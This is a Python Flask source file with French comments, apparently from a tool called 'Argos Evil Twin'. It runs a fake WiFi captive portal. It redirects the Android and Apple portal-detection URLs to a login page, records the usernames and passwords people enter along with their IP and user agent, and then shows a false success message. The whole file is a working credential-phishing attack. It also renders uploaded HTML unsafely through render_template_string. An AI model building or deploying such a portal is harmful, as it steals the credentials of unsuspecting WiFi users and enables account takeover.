#!/usr/bin/env python3
"""
Serveur de portail captif pour Argos Evil Twin
Utilise le fichier HTML uploadé depuis l'application Android
"""
from flask import Flask, request, redirect, render_template_string, jsonify
import os
import json
import logging
from datetime import datetime

app = Flask(__name__)

# Configuration des chemins
CAPTURES_DIR = "/home/kali/argos/captures"
TEMPLATE_DIR = "/home/kali/argos/templates"
LOG_FILE = "/home/kali/argos/logs/capture_server.log"

# Créer les dossiers s'ils n'existent pas
os.makedirs(CAPTURES_DIR, exist_ok=True)
os.makedirs(TEMPLATE_DIR, exist_ok=True)
os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)

# Configuration du logging
logging.basicConfig(
    filename=LOG_FILE,
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)

# Template par défaut si aucun n'est fourni
DEFAULT_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <title>Connexion WiFi</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body { 
            font-family: Arial, sans-serif; 
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
        }
        .container { 
            background: white;
            padding: 30px;
            border-radius: 10px;
            box-shadow: 0 10px 30px rgba(0,0,0,0.3);
            width: 90%;
            max-width: 400px;
        }
        h1 { color: #333; text-align: center; }
        input { 
            width: 100%;
            padding: 12px;
            margin: 10px 0;
            border: 1px solid #ddd;
            border-radius: 5px;
            box-sizing: border-box;
        }
        button { 
            width: 100%;
            padding: 12px;
            background: #667eea;
            color: white;
            border: none;
            border-radius: 5px;
            font-size: 16px;
            cursor: pointer;
        }
        button:hover { background: #5a67d8; }
    </style>
</head>
<body>
    <div class="container">
        <h1>Connexion WiFi Requise</h1>
        <form method="POST" action="/login">
            <input type="text" name="username" placeholder="Nom d'utilisateur" required>
            <input type="password" name="password" placeholder="Mot de passe" required>
            <button type="submit">Se connecter</button>
        </form>
    </div>
</body>
</html>
"""

def get_template():
    """Récupère le template HTML uploadé depuis l'app Android ou utilise celui par défaut"""
    # Vérifier si un fichier HTML a été spécifié via variable d'environnement
    template_file = os.environ.get('TEMPLATE_FILE', '')
    
    if template_file and os.path.exists(template_file):
        logging.info(f"Utilisation du template: {template_file}")
        with open(template_file, 'r', encoding='utf-8') as f:
            return f.read()
    
    # Chercher le dernier fichier HTML uploadé dans le dossier templates
    template_files = []
    if os.path.exists(TEMPLATE_DIR):
        for file in os.listdir(TEMPLATE_DIR):
            if file.endswith('.html'):
                template_files.append(os.path.join(TEMPLATE_DIR, file))
    
    if template_files:
        # Utiliser le plus récent (celui uploadé depuis l'app)
        latest = max(template_files, key=os.path.getmtime)
        logging.info(f"Utilisation du template uploadé: {latest}")
        with open(latest, 'r', encoding='utf-8') as f:
            return f.read()
    
    logging.warning("Aucun template trouvé, utilisation du template par défaut")
    return DEFAULT_TEMPLATE

def save_capture(data):
    """Sauvegarde les données capturées"""
    capture = {
        "timestamp": datetime.now().isoformat(),
        "ip": request.remote_addr,
        "user_agent": request.headers.get('User-Agent', ''),
        "data": data
    }
    
    # Sauvegarder dans un fichier JSON
    capture_file = os.path.join(CAPTURES_DIR, f"capture_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json")
    with open(capture_file, 'w') as f:
        json.dump(capture, f, indent=2)
    
    # Aussi logger l'info
    logging.info(f"Capture sauvegardée: {capture_file}")
    logging.info(f"Data: {data}")
    
    print(f"[CAPTURE] {capture['ip']}: {data}")

@app.route('/', defaults={'path': ''})
@app.route('/<path:path>')
def catch_all(path):
    """Redirige toutes les requêtes vers le portail"""
    # Utiliser la fonction get_template qui cherche le fichier uploadé
    template = get_template()
    return render_template_string(template)

@app.route('/login', methods=['POST'])
def login():
    """Capture les credentials"""
    username = request.form.get('username', '')
    password = request.form.get('password', '')
    
    # Sauvegarder la capture
    save_capture({
        'username': username,
        'password': password
    })
    
    # Rediriger avec un message de succès
    return """
    <!DOCTYPE html>
    <html>
    <head>
        <title>Connexion réussie</title>
        <meta name="viewport" content="width=device-width, initial-scale=1">
        <style>
            body { 
                font-family: Arial, sans-serif;
                background: #4CAF50;
                color: white;
                display: flex;
                justify-content: center;
                align-items: center;
                height: 100vh;
                margin: 0;
                text-align: center;
            }
            .message { font-size: 24px; }
        </style>
    </head>
    <body>
        <div class="message">
            ✓ Connexion réussie!<br>
            <small>Vous pouvez maintenant naviguer sur Internet</small>
        </div>
    </body>
    </html>
    """

@app.route('/generate_204')
@app.route('/gen_204')
def generate_204():
    """Endpoints Android/iOS pour détection de portail captif"""
    return redirect('/', code=302)

@app.route('/hotspot-detect.html')
@app.route('/library/test/success.html')
def apple_captive():
    """Endpoints Apple pour détection de portail captif"""
    return redirect('/', code=302)

if __name__ == '__main__':
    print("[*] Serveur de capture démarré sur le port 80")
    print(f"[*] Les captures seront sauvegardées dans: {CAPTURES_DIR}")
    print(f"[*] Logs disponibles dans: {LOG_FILE}")
    app.run(host='0.0.0.0', port=80, debug=False)